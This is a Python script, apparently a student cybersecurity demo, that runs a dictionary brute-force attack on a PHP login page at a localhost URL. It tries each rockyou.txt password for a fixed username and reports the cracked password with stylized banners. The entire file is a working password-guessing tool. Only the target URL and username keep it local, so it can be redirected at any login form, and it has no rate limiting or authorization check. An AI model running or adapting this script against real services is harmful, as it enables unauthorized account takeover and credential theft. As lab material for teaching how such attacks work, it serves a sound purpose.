import requests
import time
import sys

# ANSI color codes for terminal styling
class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    PURPLE = '\033[95m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    END = '\033[0m'

# Configuration
target_url = "http://localhost/Cybersec/authenticate.php"
username = "hamza"
password_file = "rockyou.txt"

def print_banner():
    """Display a cool banner"""
    banner = f"""
{Colors.CYAN}{Colors.BOLD}
╔══════════════════════════════════════════════════════╗
║                  🔓 BRUTE FORCE DEMO                 ║
║                 Cybersecurity Project                ║
╚══════════════════════════════════════════════════════╝
{Colors.END}
{Colors.YELLOW}🎯 Target URL:{Colors.END} {Colors.WHITE}{target_url}{Colors.END}
{Colors.YELLOW}👤 Username:{Colors.END}  {Colors.WHITE}{username}{Colors.END}
{Colors.YELLOW}📁 Wordlist:{Colors.END}  {Colors.WHITE}{password_file}{Colors.END}
"""
    print(banner)

def print_progress_bar(current, total, password):
    """Display a progress bar"""
    bar_length = 30
    progress = current / total
    filled = int(bar_length * progress)
    bar = '█' * filled + '░' * (bar_length - filled)
    
    print(f"\r{Colors.BLUE}Progress: [{bar}] {current}/{total} ({progress*100:.1f}%) - Testing: {password[:15]}...{Colors.END}", end='', flush=True)

def try_login(username, password):
    """Try to login with given credentials"""
    data = {
        'username': username,
        'password': password
    }
    
    response = requests.post(target_url, data=data, allow_redirects=False)
    return response

def brute_force_attack():
    """Read passwords from file and try each one"""
    print_banner()
    
    try:
        with open(password_file, 'r', encoding='utf-8', errors='ignore') as f:
            passwords = [p.strip() for p in f.read().strip().split('\n') if p.strip()]
    except FileNotFoundError:
        print(f"{Colors.RED}❌ Error: {password_file} not found!{Colors.END}")
        return
    
    total_passwords = len(passwords)
    print(f"{Colors.PURPLE}🔄 Loading {total_passwords} passwords from wordlist...{Colors.END}")
    time.sleep(1)
    
    print(f"\n{Colors.BOLD}{Colors.UNDERLINE}🚀 ATTACK INITIATED{Colors.END}")
    print(f"{Colors.WHITE}{'='*60}{Colors.END}\n")
    
    for i, password in enumerate(passwords, 1):
        # Update progress bar
        print_progress_bar(i, total_passwords, password)
        
        # Clear progress bar and show current attempt
        print(f"\r{Colors.CYAN}🔍 Attempt {i:3d}:{Colors.END} {Colors.WHITE}Testing '{password}'{Colors.END}" + " "*20)
        
        response = try_login(username, password)
        
        # Check if login was successful
        if response.status_code == 302:
            redirect_location = response.headers.get('Location', '')
            if 'welcome.php' in redirect_location:
                print(f"\n{Colors.GREEN}{Colors.BOLD}🎉 BREAKTHROUGH! PASSWORD CRACKED! 🎉{Colors.END}")
                print(f"{Colors.GREEN}{'='*60}{Colors.END}")
                print(f"{Colors.GREEN}✅ Valid Credentials Found:{Colors.END}")
                print(f"{Colors.WHITE}   👤 Username: {Colors.YELLOW}{username}{Colors.END}")
                print(f"{Colors.WHITE}   🔑 Password: {Colors.YELLOW}{password}{Colors.END}")
                print(f"{Colors.GREEN}   🎯 Attack Success Rate: {Colors.YELLOW}{i}/{total_passwords} ({(i/total_passwords)*100:.1f}%){Colors.END}")
                print(f"{Colors.GREEN}{'='*60}{Colors.END}")
                return password
            else:
                print(f"{Colors.RED}   ❌ Failed (redirected to login){Colors.END}")
        else:
            print(f"{Colors.RED}   ❌ Failed (status: {response.status_code}){Colors.END}")
        
        # Small delay with spinner effect
        for dot in ['⠋', '⠙', '⠹', '⠸', '⠼', '⠴', '⠦', '⠧', '⠇', '⠏']:
            print(f"\r{Colors.BLUE}{dot} Processing...{Colors.END}", end='', flush=True)
            time.sleep(0.01)
        print(f"\r{' '*20}", end='\r')  # Clear spinner
    
    # Attack completed without success
    print(f"\n{Colors.RED}{Colors.BOLD}💥 ATTACK COMPLETED - NO VALID CREDENTIALS FOUND{Colors.END}")
    print(f"{Colors.RED}{'='*60}{Colors.END}")
    print(f"{Colors.YELLOW}📊 Attack Summary:{Colors.END}")
    print(f"{Colors.WHITE}   🎯 Passwords Tested: {Colors.RED}{total_passwords}{Colors.END}")
    print(f"{Colors.WHITE}   💀 Success Rate: {Colors.RED}0%{Colors.END}")
    print(f"{Colors.YELLOW}💡 Suggestions:{Colors.END}")
    print(f"{Colors.WHITE}   • Try a different wordlist{Colors.END}")
    print(f"{Colors.WHITE}   • Check target URL configuration{Colors.END}")
    print(f"{Colors.WHITE}   • Verify form field names{Colors.END}")
    return None

if __name__ == "__main__":
    try:
        result = brute_force_attack()
        if result:
            print(f"\n{Colors.GREEN}🏆 Mission Accomplished! Exiting...{Colors.END}")
        else:
            print(f"\n{Colors.RED}❌ Mission Failed! Exiting...{Colors.END}")
    except KeyboardInterrupt:
        print(f"\n\n{Colors.YELLOW}⚠️  Attack interrupted by user! Exiting safely...{Colors.END}")
    except Exception as e:
        print(f"\n{Colors.RED}💀 Fatal Error: {e}{Colors.END}")